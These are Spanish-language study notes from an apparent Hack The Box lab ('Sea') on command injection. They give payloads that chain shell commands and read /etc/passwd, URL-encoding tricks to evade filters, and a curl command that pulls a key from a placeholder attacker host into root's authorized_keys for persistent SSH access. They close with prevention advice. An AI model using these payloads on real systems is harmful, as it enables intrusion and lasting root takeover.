# Inyección de comandos (Command Injection)

## Qué es
La **inyección de comandos** ocurre cuando una app pasa entrada del usuario
directamente a un shell del sistema (`system()`, `os.system()`, `exec()`, backticks)
sin saneamiento. El atacante encadena sus propios comandos al comando legítimo.
En la máquina HTB *Sea* un **dashboard de admin que corre como root** ejecuta
comandos del sistema → RCE directa como root.

## Dónde ocurre (ej. dashboard)
- Panel web que "ejecuta un comando" por ti (ping, whoami, status) y concatena tu
  input: `system("ping " + inputUsuario)`.
- El input viaja en una petición HTTP; inspeccionándola con **Burp Suite** ves el
  parámetro y cómo se refleja → detectas que puedes inyectar.

## Técnicas (de los apuntes)

### Encadenar y comentar lo que sobra (`#`)
El dashboard suele añadir un operador o comando al final (p.ej. `| whoami` de
rella, o `; ping x`). Lo **neutralizas con `#`** (comentario de shell):
    cat /etc/passwd; whoami # |
> El `;` separa comandos; `whoami` corre; el `#` comenta el `|` que la app
> concatenaba atrás, evitando romper la sintaxis. Lees `/etc/passwd` y confirmas
> el usuario (root) → RCE confirmada.

### URL-encoding para burlar filtros (truco JS)
Si el input pasa por JS o un WAF que filtra `&`, `|`, `;`, los **codificas**.
Truco de voz-a-texto corregido (codificar todos los `&` de la URL actual):
    window.location.href = window.location.href.replace(/&/g, "%26");
> `replace(/&/g, "%26")` cambia cada `&` por su forma URL-encoded `%26`, para que
> el navegador/WAF no lo trate como separador de parámetros. Úsalo para empaquetar
> payloads (`;`, `|`, `/` → `%3B %7C %2F`) cuando un filtro los bloquea.

### Escritura de clave SSH → root persistente (authorized_keys)
Si el dashboard corre como **root**, inyectas un comando que descarga tu clave
pública y la deja en `authorized_keys` de root:
    cat /etc/passwd; curl http://TU_IP/id_rsa.pub -o /root/.ssh/authorized_keys #
> `curl` baja tu `id_rsa.pub` (hospedada en tu `python3 -m http.server`, ver
> http-server.md) y la escribe en `/root/.ssh/authorized_keys`. Ahora puedes
> `ssh root@objetivo` sin contraseña → acceso root persistente.
> El `#` comenta lo que la app añada. Generas tu par con `ssh-keygen` (abajo).

## Generar tu par de claves (ssh-keygen)
    ssh-keygen -t ed25519 -f ./id_rsa
> Crea `id_rsa` (privada) e `id_rsa.pub` (pública). Sirves la `.pub` con el
> servidor HTTP y la inyectas como arriba.

## Cadena completa (HTB *Sea*, resumen)
1. wfuzz descubre el dashboard oculto (wfuzz.md).
2. Burp detecta que el dashboard ejecuta comandos → inyección.
3. `cat /etc/passwd; whoami # |` → confirmas RCE como root.
4. Obtienes hashes de usuario → `hashcat -m 3200` los crackea (hashcat.md).
5. Inyección escribe tu `id_rsa.pub` en `/root/.ssh/authorized_keys` (curl).
6. `ssh root@objetivo` → cambias el password de root y lees la flag.

## Prevención (para tus propias apps)
- Nunca pasar input de usuario a un shell. Usa APIs de lenguaje (exec con
  argumentos separados, sin concatenar strings).
- Lista blanca de comandos/parámetros; escapa metadatos (`; | & $ ( ) < >`).
- Corre el servicio con el menor privilegio posible (NO root en el dashboard).

## Cuándo usarlo
En la fase de explotación web: al encontrar un panel que "corre comandos" o
cualquier endpoint que refleje ejecución de sistema.
